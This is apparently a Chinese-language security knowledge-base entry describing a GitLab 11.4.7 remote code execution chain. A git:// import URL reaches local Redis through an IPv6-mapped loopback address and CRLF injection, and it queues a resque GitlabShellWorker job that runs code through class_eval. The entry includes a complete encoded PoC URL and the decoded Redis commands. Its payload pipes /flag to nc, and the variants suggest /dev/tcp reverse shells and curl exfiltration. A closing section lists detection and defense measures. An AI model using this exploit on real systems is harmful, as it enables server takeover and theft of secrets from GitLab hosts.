---
id: web-generic-ssrf-gitlab-git-url-crlf-redis-resque-rce
title: GitLab 项目导入 git:// URL 注入 Redis：resque 投递 GitlabShellWorker class_eval 执行命令
type: scenario
domain: web
path: web/generic/ssrf
technique: gitlab-git-url-crlf-redis-resque-rce
tags:
- gitlab
- redis
- resque
- git-protocol
- crlf
- ssrf
- rce
- internal-service
cve: []
severity: critical
confidence: medium
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V952
  verified_at: '2026-11-18T04:46:45+08:00'
  notes: 已对照原文核对：git:// IPv6 映射回环:6379、%0D%0A multi/sadd/lpush/exec 注入、GitlabShellWorker class_eval 任务 JSON 与原文 payload 一致；原文明确要求认证 GitLab 账号并链接 GitLab 11.4.7 复现（环境版本，未设受影响区间）。未复现。
url: /docs/web/generic/ssrf/web-generic-ssrf-gitlab-git-url-crlf-redis-resque-rce/
draft: false
kb_aliases:
- GitLab 11.4.7 RCE
- git protocol Redis 注入
- GitlabShellWorker class_eval
- resque 队列注入
- system_hook_push
- git:// SSRF
---

## 一句话结论

GitLab 的"通过 URL 导入仓库"功能会按用户提供的 `git://` URL 由服务端发起 git 请求；URL 路径中的 CRLF 与 Redis 命令未被过滤，攻击者可用 IPv6 映射回环地址连接本机 6379，把 `multi`/`sadd`/`lpush`/`exec` 注入 Redis，向 resque 队列投递一个 `GitlabShellWorker` 任务；worker 执行任务时对攻击者提供的字符串调用 `class_eval`，从而执行任意 Ruby/系统命令。

## 原理

- GitLab 的项目导入允许用户填写远程仓库 URL，服务端用 git 客户端访问该 URL。git 协议 URL 形如 `git://host:port/path`，其中的 path 会被原样用于后续请求。
- `git://[0:0:0:0:0:ffff:127.0.0.1]:6379/...` 使用 IPv6 映射 IPv4 回环地址，绕过只检查 `127.0.0.1` 字符串的 SSRF 防护，实际连到本机 Redis 6379。
- URL 中经过编码的 `%0D%0A` 在协议处理中变成 CRLF，Redis 的 inline 协议（不以 `*` 开头的行按空格切分执行）会逐行执行注入的命令。攻击者构造：`multi` → `sadd resque:gitlab:queues system_hook_push` → `lpush resque:gitlab:queue:system_hook_push "<恶意任务 JSON>"` → `exec`，把任务写入 GitLab 的 resque 队列。
- 任务 JSON 指定 `class: GitlabShellWorker`、`args: ["class_eval", "<Ruby 代码>"]`。GitLab 的 resque worker 反序列化任务后调用 `GitlabShellWorker#class_eval`，把第二个参数当 Ruby 代码求值，例如 `open('|cat /flag | nc 127.0.0.1 2222').read` 执行系统命令并回连。
- 为什么成立：导入功能信任用户 URL；git 客户端允许 `git://`；Redis 与 GitLab 同机且无认证；resque 任务反序列化后按类名/参数调用业务方法，`class_eval` 方法本身把字符串当代码执行。三个条件叠加即 RCE。

## 触发条件

- GitLab 版本存在该导入 URL 过滤缺陷（原文以 GitLab 11.4.7 环境复现）。
- 攻击者拥有可登录/注册的 GitLab 账号并能创建项目、使用"通过 URL 导入仓库"。
- GitLab 内置 Redis（6379）与 Web 同机可达，且未设置认证/网络隔离。
- GitLab resque worker 正常运行（Sidekiq/resque 处理 `system_hook_push` 队列）。
- 目标能执行 `nc` 等命令或攻击者能通过其他方式观察命令结果。

## 利用步骤

1. 登录 GitLab，新建项目，选择"通过 URL 导入仓库"（Import project by URL）。
2. 在 URL 中填入构造好的 `git://[0:0:0:0:0:ffff:127.0.0.1]:6379/<CRLF 注入的 Redis 命令>/x.git`。
3. 提交导入，GitLab 的 git 客户端连接本机 Redis 并执行注入的 RESP/inline 命令，把恶意任务写入 resque 队列。
4. 在攻击者主机监听 `nc -lvp 2222`；resque worker 取到任务后执行 `class_eval` 中的命令，把结果（如 `/flag`）通过 nc 回连。
5. 可把命令替换为反弹 shell 或读取 GitLab 配置/密钥，进一步横向。

## PoC

```text
# URL 结构（核心部分；%0D%0A 为 CRLF，%20 为空格）
git://[0:0:0:0:0:ffff:127.0.0.1]:6379/%0D%0A%20multi%0D%0A%20sadd%20resque:gitlab:queues%20system_hook_push%0D%0A%20lpush%20resque:gitlab:queue:system_hook_push%20%22%7B%5C%22class%5C%22%3A%5C%22GitlabShellWorker%5C%22%2C%5C%22args%5C%22%3A%5B%5C%22class%5Feval%5C%22%2C%5C%22open%28%5C%27%7Ccat%20%2Fflag%20%7C%20nc%20127%2E0%2E0%2E1%202222%5C%27%29%2Eread%5C%22%5D%2C%5C%22retry%5C%22%3A3%2C%5C%22queue%5C%22%3A%5C%22system%5Fhook%5Fpush%5C%22%2C%5C%22jid%5C%22%3A%5C%22ad52abc5641173e217eb2e52%5C%22%2C%5C%22created%5Fat%5C%22%3A1513714403%2E8122594%2C%5C%22enqueued%5Fat%5C%22%3A1513714403%2E8129568%7D%22%0D%0A%20exec%0D%0A%20exec%0D%0A/ssrf.git
```

解码后的 Redis 命令序列：

```text
multi
sadd resque:gitlab:queues system_hook_push
lpush resque:gitlab:queue:system_hook_push "{\"class\":\"GitlabShellWorker\",\"args\":[\"class_eval\",\"open('|cat /flag | nc 127.0.0.1 2222').read\"],\"retry\":3,\"queue\":\"system_hook_push\",\"jid\":\"<jid>\",\"created_at\":<ts>,\"enqueued_at\":<ts>}"
exec
exec
```

任务 JSON 中的 `args[0]` 为 `class_eval`，`args[1]` 为要执行的 Ruby 代码。

## 变体与关联

- 变体：把 `nc` 命令换成 `curl`/DNS 外带，或直接 `bash -i >& /dev/tcp/...` 反弹；任务 JSON 可构造多条任务提高成功率。
- 变体：其他基于 Redis inline 协议/SSRF 的 GitLab 导入链；若 Redis 有密码需先拿到认证信息。
- 关联：[[web-generic-ssrf-redis-inline-protocol-crlf]]——Redis inline 协议与 CRLF 注入原理；[[web-generic-ssrf-redis-lfi-requirepass-gopher-auth-write-shell]]——需要认证时的 Redis 利用。
- 关联：[[web-generic-ssrf-blind-logo-grabber-302-gopher-redis-reverse-shell]]——gopher 打 Redis 的通用链；[[web-generic-ssrf-internal-service-canary-endpoint-catalog]]——内网 Redis/resque 服务识别。
- 边界：GitLab 修复导入 URL 过滤、Redis 设置密码/ACL、GitLab 与 Redis 分离且网络隔离、resque 队列不复存在或 worker 不处理该队列时失效。

## 检测与防御

- 检测：项目导入 URL 包含 `git://`、IPv6 映射回环地址或 `%0D%0A`；Redis 出现来自 Web 进程的 `multi`/`sadd resque:*`/`lpush`/`exec` 命令；resque 队列出现 `GitlabShellWorker` + `class_eval` 任务；GitLab 主机异常派生 `cat`/`nc`/`bash` 子进程。
- 防御：升级 GitLab；导入功能只允许 http/https 并校验解析后的 IP 非回环/私网；Redis 设置强密码/ACL 并只监听受信地址；限制 GitLab 主机出站；监控 resque 任务中的危险类与方法。
